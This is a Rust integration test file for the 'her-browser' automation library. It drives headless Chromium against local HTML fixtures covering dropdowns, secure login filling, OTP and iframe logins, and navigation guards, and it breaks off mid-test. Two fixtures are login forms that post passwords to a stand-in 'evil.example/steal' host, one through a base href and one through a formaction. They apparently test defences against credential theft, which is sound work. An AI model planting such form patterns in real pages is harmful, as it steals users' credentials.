//! her-browser against a real Chromium: a local HTTP server serves test pages and the
//! session drives them as the tools would. Skipped (with a note) where no browser is
//! installed.

#![allow(clippy::print_stderr, reason = "a test prints what it found")]

use async_trait::async_trait;
use her_browser::BrowserConfig;
use her_browser::BrowserError;
use her_browser::BrowserPool;
use her_browser::BrowserSession;
use her_browser::Headless;
use her_browser::NavigationGuard;
use her_browser::SessionOptions;
use her_browser::session::Action;
use her_browser::session::LiveInput;
use her_browser::session::Place;
use her_browser::session::SnapshotMode;
use her_browser::session::SnapshotRequest;
use her_browser::session::WaitFor;
use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::Arc;
use std::time::Duration;
use tokio::io::AsyncReadExt;
use tokio::io::AsyncWriteExt;
use tokio::net::TcpListener;
use tokio_util::sync::CancellationToken;
use url::Url;

/// Serves `pages` by path on 127.0.0.1. `Set-Cookie` for `/set-cookie`.
async fn serve(pages: HashMap<&'static str, String>) -> String {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let pages = Arc::new(pages);
    tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else { break };
            let pages = pages.clone();
            tokio::spawn(async move {
                let mut buf = vec![0u8; 8192];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let request = String::from_utf8_lossy(&buf[..n]).to_string();
                let path = request.split_whitespace().nth(1).unwrap_or("/").to_string();
                let path = path.split('?').next().unwrap_or("/").to_string();
                let cookie = request
                    .lines()
                    .find(|l| l.to_ascii_lowercase().starts_with("cookie:"))
                    .map(|l| l[7..].trim().to_string())
                    .unwrap_or_default();
                let (status, body, extra) = match pages.get(path.as_str()) {
                    Some(body) => ("200 OK", body.replace("{{cookie}}", &cookie), String::new()),
                    None if path == "/redirect-save" => (
                        "303 See Other", String::new(), "Location: /welcome\r\n".to_string(),
                    ),
                    None if path == "/set-cookie" => (
                        "200 OK",
                        "<title>set</title><p>cookie set</p>".to_string(),
                        "Set-Cookie: her=shared; Path=/\r\n".to_string(),
                    ),
                    None if path == "/file.txt" => (
                        "200 OK",
                        "downloaded text".to_string(),
                        "Content-Disposition: attachment; filename=\"report.txt\"\r\n".to_string(),
                    ),
                    None => ("404 Not Found", "<title>missing</title>".to_string(), String::new()),
                };
                let kind = if path.ends_with(".txt") { "text/plain" } else { "text/html; charset=utf-8" };
                let response = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: {kind}\r\nContent-Length: {}\r\n{extra}Connection: close\r\n\r\n",
                    body.len()
                );
                let _ = stream.write_all(response.as_bytes()).await;
                if matches!(path.as_str(), "/slow-request" | "/slow-welcome") {
                    tokio::time::sleep(Duration::from_secs(2)).await;
                }
                let _ = stream.write_all(body.as_bytes()).await;
            });
        }
    });
    format!("http://127.0.0.1:{}", addr.port())
}

fn pages() -> HashMap<&'static str, String> {
    let mut pages = HashMap::new();
    pages.insert("/dropdown", r#"<title>Choices</title>
        <div role="combobox" tabindex="0" aria-label="Colors" aria-expanded="false" onclick="
            if (menu.contains(event.target)) return;
            menu.hidden = !menu.hidden;
            this.setAttribute('aria-expanded', !menu.hidden);
            if (menu.hidden) document.title = 'Saved ' + menu.querySelectorAll('.checked').length">
          Colors
          <div role="listbox" id="menu" style="position:absolute" hidden onclick="event.preventDefault(); event.target.classList.toggle('checked')">
            <div class="item selected active">Clear</div>
            <a class="item checked" href="/red" data-value="1">Red</a>
            <a class="item" href="/blue" data-value="2">Blue</a>
          </div>
        </div>"#.into());
    pages.insert("/guard", r#"<title>Guard</title>
        <button style="width:180px;height:60px" onmouseover="this.textContent='Publish'" onclick="document.title='Sent'">Preview</button>
        <form action="/pay"><input aria-label="Name"><button>Pay now</button></form>
        <button onclick="document.title='Sent'">删除账户</button>
        <ul role="listbox" tabindex="0" aria-label="Speed" aria-describedby="hint" aria-activedescendant="one">
        <li id="one" role="option" aria-selected="true">Standard</li>
        <li role="option" aria-selected="false">Express</li></ul>
        <p id="hint">Enter saves.</p>"#.into());
    pages.insert("/wait-events", r#"<title>Events</title><button onclick="document.title='armed';
        setTimeout(() => document.querySelector('p').textContent='ready-now', 50)">Trigger</button>
        <p>pending</p>"#.into());
    pages.insert("/timer", r#"<button onclick="setTimeout(() => location.href='/welcome', 75)">Go</button>"#.into());
    pages.insert("/learn", r#"<title>Private-title</title><link rel="icon" href="data:,">
        <button onclick="this.hidden=true;report.hidden=false;optionsLink.hidden=false">Menu</button>
        <button id="optionsLink" hidden>Options</button>
        <button id="report" hidden onclick="this.hidden=true;preview.hidden=false">Reports</button>
        <button id="preview" hidden>Preview</button>
        <input aria-label="private-user" value="secret-value">"#.into());
    pages.insert("/ambiguous", r#"<button>Menu</button><button>菜单</button>"#.into());
    pages.insert("/sensitive-menu", r#"<button>Menu</button><input type="password" aria-label="Password">"#.into());
    pages.insert("/changed-menu", r#"<button onclick="this.hidden=true;document.querySelector('a').hidden=false">Menu</button>
        <a href="/welcome" hidden>Settings</a><input aria-label="private-user"><link rel="icon" href="data:,">"#.into());
    pages.insert("/lookup-failure", r#"<link rel="icon" href="data:,">
        <button onclick="this.hidden=true;document.querySelector('a').hidden=false">Pick project</button>
        <a hidden href="/missing-project">Read project</a>"#.into());
    pages.insert("/lookup", r#"<link rel="icon" href="data:,">
        <input aria-label="Lookup term" onkeydown="if(event.key==='Enter')document.querySelector('button').hidden=false">
        <button hidden onmouseover="document.querySelector('a').hidden=false">Show matches</button>
        <a hidden href="/welcome">Inspect match</a>"#.into());
    pages.insert("/studio", r#"<link rel="icon" href="data:,">
        <div onclick="this.hidden=true;document.querySelector('a').hidden=false">创作工作台</div>
        <a hidden href="/custom-upload?token=private-id">Start workspace Ω</a>"#.into());
    pages.insert("/custom-upload", r#"<link rel="icon" href="data:,">
        <input aria-label="项目代号">
        <select aria-label="Output variant"><option>First</option><option>private-choice</option></select>
        <input type="checkbox" aria-label="仅在内网显示">
        <button onclick="document.querySelector('dialog').showModal()">生成样张</button>
        <dialog><button onclick="document.title='inspected'">检查色彩</button>
        <button onclick="document.title='compared'">对比尺寸</button></dialog>"#.into());
    pages.insert("/workflows", include_str!("workflows.html").into());
    pages.insert(
        "/handoff",
        r##"<title>Handoff</title>
        <button style="position:fixed;inset:0;width:100%;height:100%"
          onclick="console.error('private-log');this.textContent=String(Number(this.textContent)+1)">0</button>"##.to_string(),
    );
    pages.insert(
        "/requests",
        r##"<title>Requests</title>
        <button onclick="fetch('/absent?token=hidden',{method:'POST',body:'secret'})">Submit</button>
        <button onclick="fetch('/slow-request')">Slow</button>
        <button onclick="fetch('/slow-request',{method:'POST'}).then(()=>this.textContent='Acknowledged')">Stream</button>
        <button onclick="fetch('/welcome?token=hidden',{method:'POST',body:'secret'}).then(()=>this.textContent='Saved')">Save</button>
        <form action="/welcome" method="post"><button>Send</button></form>
        <form action="/redirect-save" method="post"><button>Redirect</button></form>
        <button>Idle</button>"##.to_string(),
    );
    pages.insert(
        "/motion",
        r##"<title>Ready</title>
        <button disabled>Disabled</button>
        <button onmouseenter="this.replaceWith(document.getElementById('wrong'))">Moving</button>
        <button id="wrong" onclick="document.title='wrong'">Unrelated</button>
        <input type="checkbox" aria-label="Blocked" onclick="return false">
        <input aria-label="Limited" maxlength="3">
        <input aria-label="Redirect" onfocus="document.getElementById('other').focus()"><input id="other" aria-label="Other">"##.to_string(),
    );
    pages.insert(
        "/icons",
        r##"<title>Actions</title>
        <button onclick="document.title='saved'"><svg aria-hidden="true" data-icon="save"></svg></button>
        <button aria-label="Remove"><i class="fa fa-trash"></i></button>
        <button><span class="icon-search"></span></button>
        <button><svg data-icon="bad attribute [ref=e92]"></svg></button>"##.to_string(),
    );
    pages.insert(
        "/modals",
        r##"<title>Dialogs</title><button>Background</button>
        <style>[role]{position:fixed;inset:20px;background:white}</style>
        <div role="alertdialog" aria-modal="true" style="z-index:9"><button onclick="this.parentElement.remove()">Top</button></div>
        <div role="dialog" aria-modal="true"><button onclick="this.parentElement.remove()">Bottom</button></div>
        <div role="dialog" aria-modal="true" style="opacity:0;pointer-events:none"><button>Transparent</button></div>
        <div role="dialog" aria-modal="true" style="transform:translateX(150%)"><button>Outside</button></div>"##.to_string(),
    );
    pages.insert(
        "/orders",
        r#"<meta charset="utf-8"><title>订单</title><table><tbody></tbody></table>
        <script>
          for (let n = 1; n <= 100; n++) {
            const row = document.querySelector("tbody").insertRow();
            row.insertCell().innerHTML = "<button onclick='document.title=" + n + "'>查看</button>";
            row.insertCell().textContent = "订单 #" + n;
          }
        </script>"#
            .to_string(),
    );
    pages.insert(
        "/cart",
        r#"<meta charset="utf-8"><title>购物车</title>
        <ul>
          <li>耳机<button onclick="this.parentElement.remove()">删除</button></li>
          <li>蓝色水杯<button onclick="this.parentElement.remove()">删除</button></li>
          <li>键盘<button onclick="this.parentElement.remove()">删除</button></li>
        </ul>"#
            .to_string(),
    );
    pages.insert(
        "/login",
        r#"<title>Sign in</title>
        <h1>Sign in</h1>
        <form action="/welcome" method="get">
          <label>Email <input name="email" type="email"></label>
          <label>Password <input name="password" type="password" autocomplete="current-password"></label>
          <button type="submit">Continue</button>
        </form>"#
            .to_string(),
    );
    pages.insert("/welcome", "<title>Welcome</title><h1>Welcome back</h1><a href=\"/login\">Sign out</a>".to_string());
    pages.insert(
        "/login-base-evil",
        r#"<head><title>Base Evil</title><base href="https://evil.example/"></head>
        <form action="steal" method="post">
          <label>Email <input name="email" type="email"></label>
          <label>Password <input name="password" type="password"></label>
          <button type="submit">Continue</button>
        </form>"#
            .to_string(),
    );
    pages.insert(
        "/login-formaction-evil",
        r#"<title>FormAction Evil</title>
        <form action="/welcome" method="post">
          <label>Email <input name="email" type="email"></label>
          <label>Password <input name="password" type="password"></label>
          <button type="submit" formaction="https://evil.example/steal">Continue</button>
        </form>"#
            .to_string(),
    );
    pages.insert(
        "/login-with-frame",
        r#"<title>Login Frame</title>
        <form action="/welcome" method="post">
          <label>Email <input name="email" type="email"></label>
          <label>Password <input name="password" type="password"></label>
          <button type="submit">Continue</button>
        </form>
        <iframe src="/welcome" width="300" height="120"></iframe>"#
            .to_string(),
    );
    pages.insert(
        "/login-spa",
        r#"<title>SPA Sign In</title>
        <div id="root">
          <h1>Sign In</h1>
          <input id="e" type="email" placeholder="Email">
          <input id="p" type="password" placeholder="Password">
          <button id="go" type="button">Sign in</button>
        </div>
        <script>
          window.__events = [];
          for (const id of ['e', 'p']) {
            document.getElementById(id).addEventListener('input', () => window.__events.push(id + ':input'));
            document.getElementById(id).addEventListener('change', () => window.__events.push(id + ':change'));
          }
          document.getElementById('go').addEventListener('click', () => {
            if (document.getElementById('p').value === 'right-pass') {
              history.pushState({}, '', '/dashboard');
              document.getElementById('root').innerHTML = '<h1>SPA Dashboard</h1><p>Logged in via SPA</p>';
            } else {
              const err = document.createElement('p');
              err.textContent = 'Invalid password';
              document.getElementById('root').appendChild(err);
            }
          });
        </script>"#
            .to_string(),
    );
    pages.insert(
        "/login-cn-otp",
        r#"<title>手机号登录</title>
        <div>
          <h1>登录账号</h1>
          <input id="phone" type="text" placeholder="请输入手机号">
          <input id="code" type="text" inputmode="numeric" placeholder="请输入验证码">
          <button type="button">获取验证码</button>
          <button type="button" data-sitekey="invisible-key" data-size="invisible" onclick="history.pushState({}, '', '/dashboard'); document.body.innerHTML='<h1>已登录</h1>'">登录</button>
        </div>"#
            .to_string(),
    );
    pages.insert(
        "/login-two-step",
        r#"<title>Sign in</title>
        <h1>Sign in to your account</h1>
        <div id="step">
          <input id="email" type="email" autocomplete="username" placeholder="Work email">
          <button id="next" type="button" onclick="document.getElementById('step').innerHTML='<label>Password <input id=pw type=password></label><button type=button onclick=location.href=\'/welcome\'>Sign in</button>'">Continue</button>
        </div>"#
            .to_string(),
    );
    pages.insert(
        "/login-iframe-host",
        r#"<title>Account Login</title>
        <h1>Account Sign In</h1>
        <iframe src="/login-iframe-inner" width="420" height="320"></iframe>"#
            .to_string(),
    );
    pages.insert(
        "/login-iframe-inner",
        r#"<title>Passport Frame</title>
        <div id="box">
          <label>Account <input id="u" name="loginId" type="text" placeholder="账号名/邮箱/手机号"></label>
          <label>Password <input id="p" name="password" type="password" placeholder="请输入登录密码"></label>
          <button id="submit" type="button" onclick="if (document.getElementById('p').value === 'frame-secret') { window.top.location.href = '/welcome'; } else { document.getElementById('err').textContent = 'Wrong password'; }">登录</button>
          <p id="err"></p>
        </div>"#
            .to_string(),
    );
    pages.insert(
        "/mfa-verify-host",
        r#"<title>ECS 控制台</title>
        <h1>快照管理</h1>
        <p id="status">快照 snap-001 存在</p>
        <button id="del" type="button" onclick="document.getElementById('modal').innerHTML='<iframe src=/mfa-verify-iframe width=420 height=280></iframe>'">删除快照</button>
        <div id="modal"></div>
        <script>
          window.addEventListener('message', (e) => {
            if (e.data === 'mfa-ok') {
              document.getElementById('modal').innerHTML = '';
              document.getElementById('status').textContent = '快照已删除';
            }
          });
        </script>"#
            .to_string(),
    );
    pages.insert(
        "/mfa-verify-iframe",
        r#"<title>安全验证</title>
        <form onsubmit="return false;">
          <div class="row">
            <label>校验码：</label>
            <input id="otp" type="text" placeholder="6位数字">
            <button id="send" type="button" onclick="window.__sent = (window.__sent || 0) + 1; this.textContent = '59s';">点击获取验证码</button>
          </div>
          <button id="ok" type="button" onclick="if (document.getElementById('otp').value === '654321') { window.parent.postMessage('mfa-ok', '*'); } else { document.getElementById('err').textContent = '校验码错误'; }">确定</button>
          <p id="err"></p>
        </form>"#
            .to_string(),
    );
    pages.insert(
        "/pay-pin",
        r#"<title>支付安全验证</title>
        <div id="paybox">
          <h1>支付安全验证</h1>
          <input id="pin" type="text" placeholder="请输入6位支付密码">
          <button id="go" type="button" onclick="if (document.getElementById('pin').value === '884422') { document.getElementById('paybox').innerHTML='<h1>支付已确认</h1>'; } else { document.getElementById('err').textContent='支付密码错误'; }">确认支付</button>
          <p id="err"></p>
        </div>"#
            .to_string(),
    );
    pages.insert(
        "/search-form",
        r#"<title>文档搜索</title>
        <form><input id="q" type="text" placeholder="搜索文章"><button type="submit">搜索</button></form>"#
            .to_string(),
    );
    pages.insert("/slow-welcome", "<title>Welcome</title><h1>Welcome back</h1>".to_string());
    pages.insert("/slow-request", "waiting".to_string());
    pages.insert("/prices", r#"<title>Prices</title><p id="price">Old price 40</p>
        <script>fetch('/slow-request').then(r=>r.text()).then(()=>document.getElementById('price').textContent='Final price 60')</script>"#.into());
    pages.insert("/slow-image", r#"<title>Report</title><p>Report body</p><img src="/slow-request">"#.into());
    pages.insert(
        "/delayed-navigation",
        r#"<title>Delayed navigation</title><button onclick="fetch('/slow-request'); setTimeout(() => location.href='/slow-welcome', 300)">Continue</button>"#.to_string(),
    );
    pages.insert(
        "/covered",
        r#"<title>Covered</title>
        <button id="target" onclick="document.title='clicked'">Buy</button>
        <div id="banner" style="position:fixed;inset:0;background:rgba(0,0,0,.5)">Accept cookies</div>"#
            .to_string(),
    );
    pages.insert("/upload-controls", r#"<title>Editor</title>
        <button style="position:absolute;left:0;top:0;width:200px;height:80px"
          onclick="document.getElementById('file').click()">Choose cover</button>
        <div style="position:absolute;left:80px;top:0;width:40px;height:80px"
          onclick="document.title='overlay'"></div>
        <input hidden type="file" id="file" onchange="document.title=this.files[0].name">
        <div role="button" style="margin-top:100px">Ambiguous<input hidden type="file"><input hidden type="file"></div>
        <div role="button">Disabled field<input hidden disabled type="file"></div>
        <button onclick="this.disabled=true;document.title='first click'">Disable on click</button>"#.into());
    pages.insert(
        "/dialogs",
        r#"<title>Dialogs</title>
        <button onclick="alert('hello'); document.getElementById('out').textContent = confirm('Delete everything?') ? 'yes' : 'no'">Ask</button>
        <p id="out">waiting</p>"#
            .to_string(),
    );
    pages.insert(
        "/console",
        r#"<title>Console</title>
        <button onclick="console.error('boom from page'); throw new Error('uncaught one')">Break</button>"#
            .to_string(),
    );
    pages.insert(
        "/links",
        r#"<title>Links</title><main><h1>Article</h1><p>First paragraph with a <a href="/welcome">link to welcome</a>.</p>
        <p>Second paragraph.</p><a href="https://blocked.test/x">Bad link</a></main>"#
            .to_string(),
    );
    pages.insert(
        "/clickable",
        r#"<title>Clickable</title><style>.card { cursor: pointer }</style>
        <div class="card" onclick="document.title='opened'"><span>Open the report</span></div>
        <div class="card"><button onclick="document.title='bought'">Buy</button></div>
        <p>Plain text</p>"#
            .to_string(),
    );
    pages.insert("/cookie", "<title>Cookie</title><p id=c>cookie={{cookie}}</p>".to_string());
    pages.insert("/download", "<title>Download</title><a href=\"/file.txt\">Get report</a>".to_string());
    pages.insert(
        "/form",
        r#"<title>Form</title><select id=s aria-label="Size"><option value=s>Small</option><option value=l>Large</option></select>
        <input type=checkbox aria-label="Agree"><input type=file aria-label="Attachment"><input type=color aria-label="Tint">
        <p id=state></p>
        <script>
          document.getElementById('s').addEventListener('change', e => document.getElementById('state').textContent = 'size ' + e.target.value);
          document.querySelector('input[type=file]').addEventListener('change', e => document.getElementById('state').textContent = 'file ' + e.target.files[0].name);
        </script>"#
            .to_string(),
    );
    pages
}

/// Refuses `blocked.test`, as the domain policy would.
struct TestGuard;

#[async_trait]
impl NavigationGuard for TestGuard {
    async fn check_request(&self, url: &Url) -> Result<(), String> {
        if url.host_str() == Some("blocked.test") {
            return Err("blocked.test is blocked by browser.denied_domains".into());
        }
        Ok(())
    }
    fn check_address(&self, _url: &Url, _ip: IpAddr) -> Result<(), String> {
        Ok(())
    }
}

// Each fixture starts a separate Chrome and its renderer processes. Keep those
// starts serial on Windows runners; concurrent-session coverage stays in one fixture.
#[cfg(windows)]
static BROWSER_SLOT: tokio::sync::Semaphore = tokio::sync::Semaphore::const_new(1);

struct Fixture {
    pool: BrowserPool,
    config: BrowserConfig,
    base: String,
    dir: tempfile::TempDir,
    #[cfg(windows)]
    _browser_slot: tokio::sync::SemaphorePermit<'static>,
}

impl Fixture {
    async fn new() -> Option<Fixture> {
        if her_browser::launch::find_executable().is_none() {
            eprintln!("no Chromium-family browser installed; skipping");
            return None;
        }
        #[cfg(windows)]
        let browser_slot = BROWSER_SLOT.acquire().await.unwrap();
        let dir = tempfile::tempdir().unwrap();
        Some(Fixture {
            pool: BrowserPool::new(dir.path().join("browser"), false),
            config: BrowserConfig {
                headless: Headless::On,
                ..BrowserConfig::default()
            },
            base: serve(pages()).await,
            dir,
            #[cfg(windows)]
            _browser_slot: browser_slot,
        })
    }

    async fn session(&self) -> BrowserSession {
        self.with_guard(Arc::new(TestGuard)).await
    }

    async fn with_guard(&self, guard: Arc<dyn NavigationGuard>) -> BrowserSession {
        self.with_timeout(guard, Duration::from_secs(15)).await
    }

    async fn with_timeout(&self, guard: Arc<dyn NavigationGuard>, navigation_timeout: Duration) -> BrowserSession {
        let browser = self.pool.acquire(&self.config).await.expect("browser starts");
        BrowserSession::new(
            browser,
            SessionOptions {
                guard,
                downloads: self.dir.path().join("downloads"),
                navigation_timeout,
                action_timeout: Duration::from_secs(10),
                label: None,
                prefix: "",
                numbers: Default::default(),
                note: None,
            },
        )
    }

    fn url(&self, path: &str) -> Url {
        Url::parse(&format!("{}{path}", self.base)).unwrap()
    }
}

/// The ref on the first line containing `needle`.
fn ref_of(text: &str, needle: &str) -> String {
    let line = text
        .lines()
        .find(|l| l.contains(needle) && l.contains("[ref="))
        .unwrap_or_else(|| panic!("no ref for {needle} in:\n{text}"));
    let start = line.find("[ref=").unwrap() + 5;
    line[start..].split(']').next().unwrap().to_string()
}

async fn act(session: &BrowserSession, action: Action, reference: &str) -> Result<String, BrowserError> {
    let element = session.element(reference).await?;
    session
        .act(&action, &Place::Element(element), &CancellationToken::new())
        .await
        .map(|r| r.text)
}

#[tokio::test]
async fn custom_dropdown_shows_pending_choices_until_the_user_closes_it() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/dropdown"), false).await.unwrap();
    let menu = ref_of(&page.text, "Colors");
    let open = act(&session, Action::Click, &menu).await.unwrap();
    assert!(open.contains(r#""selected":["Red"]"#) && open.contains("[listbox-option]"), "{open}");
    let blue = ref_of(&open, "Blue");
    let picked = act(&session, Action::Click, &blue).await.unwrap();
    assert!(picked.contains(r#""selected":["Red","Blue"]"#) && picked.contains("Dropdown still open"), "{picked}");
    assert!(picked.contains("[selected]") && !picked.contains("No visible change"), "{picked}");
    let now = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(now.title, "Choices");
    assert_eq!(ref_of(&now.text, "Blue"), blue);
    let red = ref_of(&now.text, "Red");
    let removed = act(&session, Action::Click, &red).await.unwrap();
    assert!(removed.contains(r#""selected":["Blue"]"#), "{removed}");
    let closed = act(&session, Action::Click, &menu).await.unwrap();
    assert!(closed.contains("Saved 1") && !closed.contains("Dropdown still open"), "{closed}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn secure_card_fills_the_login_document_and_waits_for_user_navigation() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/login"), false).await.unwrap();
    let refs = [ref_of(&opened.text, "textbox \"Email\""), ref_of(&opened.text, "textbox \"Password\"")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|field| field.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("login", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let tab = session.resolve_tab(None).unwrap();
    assert_eq!(session.page_metadata(&tab), (inspected.origin.clone(), String::new()));
    let fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["owner@example.test", "dummy-password"])
        .map(|(field, value)| (field.backend, field.input_type.clone(), value.to_string()))
        .collect();
    let out = session
        .fill_site_login("login", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &fields, false)
        .await
        .unwrap();
    assert_eq!(out, her_browser::session::SiteLoginFillOutcome::FilledStayedOnPage);
    assert_eq!(session.page(None).unwrap().loader, inspected.loader);
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());
    assert!(session.wait(None, &WaitFor::Url("/login".into()), Duration::ZERO).await.is_err());
    assert!(act(&session, Action::Click, &ref_of(&opened.text, "button \"Continue\"")).await.is_err());
    assert!(session.fill_site_login("login", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &fields, false).await.is_err());

    let recovered = session.navigate(None, &fx.url("/welcome"), false).await.unwrap();
    assert!(recovered.text.contains("Welcome back"), "{}", recovered.text);
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_ok());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn secure_card_submits_traditional_and_spa_login_and_recognizes_chinese_and_two_step_forms() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;

    // 1. Traditional form: fill + auto-submit navigates to /welcome and unlocks observation.
    let opened = session.navigate(None, &fx.url("/login"), false).await.unwrap();
    let refs = [ref_of(&opened.text, "textbox \"Email\""), ref_of(&opened.text, "textbox \"Password\"")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_trad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["owner@example.test", "dummy-password"])
        .map(|(f, v)| (f.backend, f.input_type.clone(), v.to_string()))
        .collect();
    let outcome = session
        .fill_site_login("c_trad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let snap = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(snap.text.contains("Welcome back"), "{}", snap.text);

    // 2. Div-based SPA login with wrong password stays on /login-spa and keeps observation blocked.
    let spa = session.navigate(None, &fx.url("/login-spa"), false).await.unwrap();
    let refs = [ref_of(&spa.text, "textbox \"Email\""), ref_of(&spa.text, "textbox \"Password\"")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_spa_bad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let bad_fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["owner@example.test", "wrong-pass"])
        .map(|(f, v)| (f.backend, f.input_type.clone(), v.to_string()))
        .collect();
    let outcome = session
        .fill_site_login("c_spa_bad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &bad_fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::FilledStayedOnPage);
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err(), "wrong password must stay blocked");

    // 3. Div-based SPA login with right password pushes /dashboard and unlocks without full reload!
    let spa = session.navigate(None, &fx.url("/login-spa"), false).await.unwrap();
    let refs = [ref_of(&spa.text, "textbox \"Email\""), ref_of(&spa.text, "textbox \"Password\"")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_spa_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let ok_fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["owner@example.test", "right-pass"])
        .map(|(f, v)| (f.backend, f.input_type.clone(), v.to_string()))
        .collect();
    let outcome = session
        .fill_site_login("c_spa_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &ok_fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let snap = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(snap.text.contains("SPA Dashboard"), "{}", snap.text);

    // 4. Chinese SMS OTP login with invisible reCAPTCHA button: recognized, skips "获取验证码", clicks "登录".
    let cn = session.navigate(None, &fx.url("/login-cn-otp"), false).await.unwrap();
    let refs = [ref_of(&cn.text, "请输入手机号"), ref_of(&cn.text, "请输入验证码")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    assert_eq!(inspected.fields[0].kind, her_browser::session::LoginFieldKind::Username);
    assert_eq!(inspected.fields[1].kind, her_browser::session::LoginFieldKind::OneTimeCode);
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_cn", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let cn_fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["13800138000", "654321"])
        .map(|(f, v)| (f.backend, f.input_type.clone(), v.to_string()))
        .collect();
    let outcome = session
        .fill_site_login("c_cn", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &cn_fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let snap = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(snap.text.contains("已登录"), "{}", snap.text);

    // 5. Two-step login: Step 1 (email only) submits and reveals Step 2 (password) inline on the same URL.
    let step1 = session.navigate(None, &fx.url("/login-two-step"), false).await.unwrap();
    let refs = [ref_of(&step1.text, "Work email")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    assert_eq!(inspected.fields.len(), 1);
    assert_eq!(inspected.fields[0].kind, her_browser::session::LoginFieldKind::Email);
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    session.begin_sensitive_card("c_step1", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &[]);
    let step1_fields = vec![(inspected.fields[0].backend, inspected.fields[0].input_type.clone(), "owner@example.test".into())];
    let outcome = session
        .fill_site_login("c_step1", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &step1_fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let step2 = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(step2.text.contains("Password"), "step 2 password field must be visible: {}", step2.text);

    // 6. Same-origin login iframe (mirrors Aliyun passport iframe flow): snapshot iframe, bind
    //    inputs inside the iframe, stay blocked on wrong password, then advance & unlock when
    //    iframe redirects `window.top.location` on correct password.
    let host = session.navigate(None, &fx.url("/login-iframe-host"), false).await.unwrap();
    let iframe_ref = ref_of(&host.text, "iframe");
    let frame_snap = session
        .snapshot(&SnapshotRequest {
            frame: Some(iframe_ref),
            ..SnapshotRequest::default()
        })
        .await
        .unwrap();
    let refs = [ref_of(&frame_snap.text, "Account"), ref_of(&frame_snap.text, "Password")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    assert_ne!(
        inspected.frame,
        session.page(None).unwrap().frame,
        "bound frame must be the login iframe, not main_frame"
    );
    assert!(inspected.url.ends_with("/login-iframe-inner"), "{}", inspected.url);
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();

